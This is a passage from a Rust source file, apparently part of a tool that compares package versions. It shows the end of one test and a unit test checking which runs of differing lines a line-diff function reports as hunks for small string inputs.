                changes_beyond_version_and_checksums(&confirmed, &newer),
                changes,
                "{name} {version}"
            );
        }
    }

    #[test]
    fn the_line_changes_name_each_run_of_differing_lines() {
        assert_eq!(line_changes("a\nb\nc\n", "a\nb\nc\n"), []);
        assert_eq!(line_changes("a\nb\nc\n", "a\nx\nc\n"), [hunk(2, 1, 2, 1)]);
        assert_eq!(line_changes("a\nc\n", "a\nb\nc\n"), [hunk(2, 0, 2, 1)]);
        assert_eq!(line_changes("a\nb\nc\n", "a\nc\n"), [hunk(2, 1, 2, 0)]);
        assert_eq!(
            line_changes("a\nb\nc\nd\ne\n", "x\nb\nc\ny\nz\ne\n"),
            [hunk(1, 1, 1, 1), hunk(4, 1, 4, 2)]
        );
        assert_eq!(line_changes("a\nb", "a\nb\n"), [hunk(2, 1, 2, 1)]);
        assert_eq!(line_changes("", "a\n"), [hunk(1, 0, 1, 1)]);
    }
}
